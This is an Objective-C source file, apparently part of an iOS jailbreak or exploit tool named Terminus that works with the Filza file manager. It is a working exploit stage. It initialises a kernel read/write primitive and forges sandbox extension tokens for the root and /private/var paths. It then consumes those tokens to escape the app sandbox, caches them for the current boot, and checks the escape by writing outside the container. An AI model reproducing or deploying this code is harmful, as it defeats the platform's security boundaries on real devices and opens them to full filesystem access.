#import "terminus_bridge.h"

#import <Foundation/Foundation.h>
#import <fcntl.h>
#import <sys/sysctl.h>
#import <unistd.h>

#import "terminus/krw/krw.h"
#import "terminus/krw/sandbox_token.h"

extern int64_t sandbox_extension_consume(const char *token);

static NSArray<NSString *> *gConsumedPaths;
static NSString *gLastStatus = @"";

// Shared by token issuance and the one-shot live SpringBoard bridge. Both
// paths use the process-wide Terminus KRW transport and cannot overlap.
NSObject *SamaeTerminusRunGate(void) {
    static NSObject *gate;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ gate = [NSObject new]; });
    return gate;
}

static NSString *SysctlString(const char *name) {
    char value[128] = {0};
    size_t size = sizeof value - 1;
    if (sysctlbyname(name, value, &size, NULL, 0) != 0) return nil;
    return @(value);
}

static NSURL *StateURL(NSString *name) {
    NSURL *documents = [NSFileManager.defaultManager
        URLsForDirectory:NSDocumentDirectory inDomains:NSUserDomainMask]
        .firstObject;
    return [documents URLByAppendingPathComponent:name];
}

// Sandbox tokens are bearer capabilities for this boot, so keep them out of
// the user-visible Documents directory. Status and the crash counter stay in
// Documents so they are easy to inspect/recover.
static NSURL *TokenURL(void) {
    NSFileManager *fm = NSFileManager.defaultManager;
    NSURL *base = [fm URLsForDirectory:NSApplicationSupportDirectory
                             inDomains:NSUserDomainMask].firstObject;
    if (base) {
        NSURL *directory = [base URLByAppendingPathComponent:@"Terminus"
                                                isDirectory:YES];
        if ([fm createDirectoryAtURL:directory withIntermediateDirectories:YES
                          attributes:nil error:nil]) {
            return [directory URLByAppendingPathComponent:@".terminus_tokens"];
        }
    }
    return StateURL(@".terminus_tokens");
}

// Tokens are keyed to the boot they were issued in.
static NSString *BootIdentity(void) {
    NSString *session = SysctlString("kern.bootsessionuuid");
    if (session.length) return session;
    struct timeval boot = {0};
    size_t size = sizeof boot;
    if (sysctlbyname("kern.boottime", &boot, &size, NULL, 0) != 0) return nil;
    return [NSString stringWithFormat:@"boot-%ld", (long)boot.tv_sec];
}

// One-line outcome in Documents/terminus_status.txt, readable from Filza
// itself when no console is attached.
static void RecordStatus(NSString *status) {
    gLastStatus = [status copy] ?: @"";
    NSLog(@"[Terminus] %@", status);
    NSString *line = [NSString stringWithFormat:@"%@ %@ %@ %@\n", [NSDate date],
        SysctlString("hw.machine") ?: @"?", SysctlString("kern.osversion") ?: @"?",
        status];
    [line writeToURL:StateURL(@"terminus_status.txt") atomically:YES
            encoding:NSUTF8StringEncoding error:nil];
}

static BOOL CanWriteOutsideContainer(void) {
    int fd = open("/var/mobile/.sbx_check", O_WRONLY | O_CREAT | O_TRUNC, 0644);
    if (fd < 0) return NO;
    close(fd);
    unlink("/var/mobile/.sbx_check");
    return YES;
}

static BOOL ConsumeTokens(NSDictionary<NSString *, NSString *> *tokens) {
    gConsumedPaths = nil;
    NSMutableArray<NSString *> *consumed = [NSMutableArray array];
    for (NSString *path in tokens) {
        int64_t handle = sandbox_extension_consume(tokens[path].UTF8String);
        NSLog(@"[Terminus] consume %@ -> handle %lld", path, handle);
        if (handle >= 0) [consumed addObject:path];
    }
    BOOL escaped = consumed.count > 0 && CanWriteOutsideContainer();
    if (escaped) gConsumedPaths = [consumed copy];
    return escaped;
}

bool terminus_issue_tokens_in_active_session(NSString **error) {
    if (!krw_is_ready()) {
        if (error) *error = @"Terminus KRW is not initialized";
        return false;
    }
    krw_log_block_t logger = ^(NSString *line) {
        NSLog(@"[Terminus] %@", line);
    };
    NSString *failure = nil;
    NSDictionary<NSString *, NSString *> *tokens = krw_sandbox_issue_tokens(
        @[@"/", @"/private/var"], logger, &failure);
    if (!tokens.count) {
        if (error) *error = failure ?: @"sandbox tokens were not issued";
        RecordStatus([NSString stringWithFormat:@"live session token issue failed: %@",
            failure ?: @"unknown"]);
        return false;
    }
    NSString *boot = BootIdentity();
    if (!boot.length || ![@{@"boot": boot, @"tokens": tokens}
            writeToURL:TokenURL() atomically:YES]) {
        if (error) *error = @"sandbox tokens could not be cached for this boot";
        RecordStatus(@"live session tokens issued but cache write failed");
        return false;
    }
    if (!ConsumeTokens(tokens)) {
        if (error) *error = @"sandbox tokens were issued but file access stayed closed";
        RecordStatus(@"live session tokens issued but sandbox stayed closed");
        return false;
    }
    RecordStatus(@"OK: sandbox tokens consumed during live session");
    return true;
}

bool terminus_os_supported(void) {
    NSString *build = SysctlString("kern.osversion");
    return [build hasPrefix:@"24A"] || [build hasPrefix:@"24B"];
}

bool terminus_consume_cached_tokens(void) {
    NSDictionary *cache =
        [NSDictionary dictionaryWithContentsOfURL:TokenURL()];
    NSString *boot = BootIdentity();
    NSDictionary *tokens = cache[@"tokens"];
    if (!boot.length || ![cache[@"boot"] isEqual:boot] ||
        ![tokens isKindOfClass:NSDictionary.class] || !tokens.count) {
        return false;
    }
    BOOL escaped = ConsumeTokens(tokens);
    if (escaped) RecordStatus(@"OK: cached sandbox tokens consumed");
    else NSLog(@"[Terminus] cached tokens rejected");
    return escaped;
}

// A run that takes the device down never reaches the cleanup below, so the
// counter survives. After two such runs the exploit stays off until the user
// deletes Documents/.terminus_attempts.
static const NSInteger kMaximumUnfinishedAttempts = 2;

int terminus_sandbox_escape(void) {
  @synchronized (SamaeTerminusRunGate()) {
    @autoreleasepool {
        gConsumedPaths = nil;
        gLastStatus = @"";
        NSURL *attemptsURL = StateURL(@".terminus_attempts");
        NSInteger attempts = [[NSString stringWithContentsOfURL:attemptsURL
            encoding:NSUTF8StringEncoding error:nil] integerValue];
        if (attempts >= kMaximumUnfinishedAttempts) {
            RecordStatus([NSString stringWithFormat:
                @"disabled: %ld earlier runs did not finish. Delete "
                @"Documents/.terminus_attempts to try again.", (long)attempts]);
            return -10;
        }
        [[NSString stringWithFormat:@"%ld\n", (long)attempts + 1]
            writeToURL:attemptsURL atomically:YES encoding:NSUTF8StringEncoding
                 error:nil];

        krw_log_block_t logger = ^(NSString *line) {
            NSLog(@"[Terminus] %@", line);
        };
        int status = krw_init(logger);
        if (status == KRWStatusSlideStaged) status = krw_init(logger);
        if (status != KRWStatusOK) {
            // krw_init can fail after starting its ANE transport. Drain any
            // pending unloads before another attempt in this app process.
            // Save the original error first: krw_deinit clears it on success.
            NSString *initError = [krw_last_error() copy] ?: @"unknown";
            int closed = krw_deinit();
            NSString *cleanupError = closed == KRWStatusOK ? @"" :
                [NSString stringWithFormat:@"; cleanup failed (%d): %@",
                    closed, krw_last_error()];
            RecordStatus([NSString stringWithFormat:@"krw_init failed (%d): %@%@",
                status, initError, cleanupError]);
            // A clean refusal (unsupported geometry, no network for the
            // kernelcache, ...) is not a crash.
            [NSFileManager.defaultManager removeItemAtURL:attemptsURL error:nil];
            return -1;
        }

        NSString *failure = nil;
        NSDictionary<NSString *, NSString *> *tokens = krw_sandbox_issue_tokens(
            @[@"/", @"/private/var"], logger, &failure);
        int closed = krw_deinit();
        NSLog(@"[Terminus] krw_deinit=%d", closed);
        [NSFileManager.defaultManager removeItemAtURL:attemptsURL error:nil];
        if (!tokens.count) {
            RecordStatus([NSString stringWithFormat:@"no sandbox tokens: %@",
                failure ?: @"unknown"]);
            return -2;
        }

        NSString *boot = BootIdentity();
        if (boot.length) {
            [@{@"boot": boot, @"tokens": tokens}
                writeToURL:TokenURL() atomically:YES];
        }
        BOOL escaped = ConsumeTokens(tokens);
        RecordStatus(escaped ? @"OK: sandbox tokens consumed" :
            @"tokens issued but the sandbox is still closed");
        return escaped ? 0 : -3;
    }
  }
}

NSArray<NSString *> *terminus_consumed_paths(void) {
    return gConsumedPaths ?: @[];
}

NSString *terminus_last_status(void) {
    return gLastStatus ?: @"";
}
